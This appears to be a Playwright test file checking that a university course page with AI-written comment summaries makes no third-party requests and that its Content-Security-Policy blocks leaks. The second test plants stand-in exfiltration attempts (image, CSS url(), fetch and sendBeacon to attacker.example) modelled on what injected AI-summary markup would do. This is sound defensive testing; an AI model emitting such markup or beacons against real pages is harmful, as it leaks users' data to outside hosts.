// SA-40: a course page with AI-written text makes no third-party requests,
// and the Content-Security-Policy stops one even if markup got onto the page.
//
// STRAMGT 353 has both an AI comment summary and syllabus facts. The first
// test records every request the page makes while it loads and hydrates and
// checks each one goes to this site. The second puts the image, CSS and fetch
// an injected summary would use onto the page directly and checks the browser
// refuses each one. Requests to the attacker's host are answered locally by
// page.route, so nothing leaves this machine even if a check fails.

import { expect, test } from '@playwright/test';
import { authFile, ready } from './helpers.ts';

const COURSE = '/academics/courses/stramgt-353';
const ATTACKER = 'attacker.example';

/** Requests that leave this site. data: and blob: never touch the network. */
function thirdParty(urls: string[], origin: string) {
  return urls.filter((u) => !u.startsWith('data:') && !u.startsWith('blob:') && new URL(u).origin !== origin);
}

test.describe('AI summaries on a course page', () => {
  test.use({ storageState: authFile('student') });

  test('the page makes no third-party requests and has no outside images or embeds', async ({ page, baseURL }) => {
    const urls: string[] = [];
    page.on('request', (r) => urls.push(r.url()));
    const response = await page.goto(COURSE);
    await ready(page);
    await expect(page.getByRole('heading', { name: /AI summary/ })).toBeVisible();
    await expect(page.getByRole('heading', { name: 'From the syllabus' })).toBeVisible();

    const origin = new URL(baseURL!).origin;
    expect(urls.length).toBeGreaterThan(3);
    expect(thirdParty(urls, origin)).toEqual([]);

    const outside = await page.evaluate((own) => {
      const found: string[] = [];
      const external = (u: string | null) => !!u && !u.startsWith('data:') && !u.startsWith('blob:') && new URL(u, location.href).origin !== own;
      for (const el of document.querySelectorAll<HTMLElement>('img, image, iframe, frame, embed, object, video, audio, source, script, link')) {
        for (const attr of ['src', 'href', 'data', 'poster', 'srcset']) {
          if (external(el.getAttribute(attr))) found.push(`${el.tagName} ${attr}=${el.getAttribute(attr)}`);
        }
      }
      for (const el of document.querySelectorAll<HTMLElement>('[style]')) {
        if (/url\s*\(/i.test(el.getAttribute('style') ?? '')) found.push(`style url(): ${el.getAttribute('style')}`);
      }
      return found;
    }, origin);
    expect(outside).toEqual([]);

    const csp = response?.headers()['content-security-policy'] ?? '';
    expect(csp).toMatch(/(?:^|; )img-src 'self' blob: data:(?: https:\/\/[a-z0-9]+\.public\.blob\.vercel-storage\.com)?(?:;|$)/);
    expect(csp).toMatch(/(?:^|; )connect-src 'self'(?:;|$)/);
  });

  test('the CSP blocks an outside image, CSS url() and fetch if one ever got onto the page', async ({ page }) => {
    const leaked: string[] = [];
    await page.route(`**://${ATTACKER}/**`, (route) => {
      leaked.push(route.request().url());
      return route.fulfill({ status: 204 });
    });
    await page.goto(COURSE);
    await ready(page);

    const result = await page.evaluate(async (host) => {
      const blocked: string[] = [];
      document.addEventListener('securitypolicyviolation', (e) => blocked.push(`${e.effectiveDirective} ${e.blockedURI}`));
      const img = document.createElement('img');
      img.src = `https://${host}/x.png?d=summary`;
      document.body.append(img);
      const div = document.createElement('div');
      div.style.backgroundImage = `url(https://${host}/bg.gif?d=summary)`;
      div.style.width = div.style.height = '10px';
      document.body.append(div);
      let fetched = 'not blocked';
      try {
        await fetch(`https://${host}/f?d=summary`, { mode: 'no-cors' });
      } catch {
        fetched = 'blocked';
      }
      const beaconSent = navigator.sendBeacon(`https://${host}/b`, 'summary');
      await new Promise((r) => setTimeout(r, 1500));
      return { blocked, fetched, beaconSent };
    }, ATTACKER);

    expect(result.fetched).toBe('blocked');
    // The browser may report only the origin of a blocked URL, so count by directive.
    const violations = (directive: string) => result.blocked.filter((b) => b.startsWith(`${directive} `) && b.includes(ATTACKER)).length;
    expect(violations('img-src'), result.blocked.join('\n')).toBeGreaterThanOrEqual(2); // the <img> and the CSS url()
    expect(violations('connect-src'), result.blocked.join('\n')).toBeGreaterThanOrEqual(1); // fetch and sendBeacon
    expect(leaked).toEqual([]);
  });
});
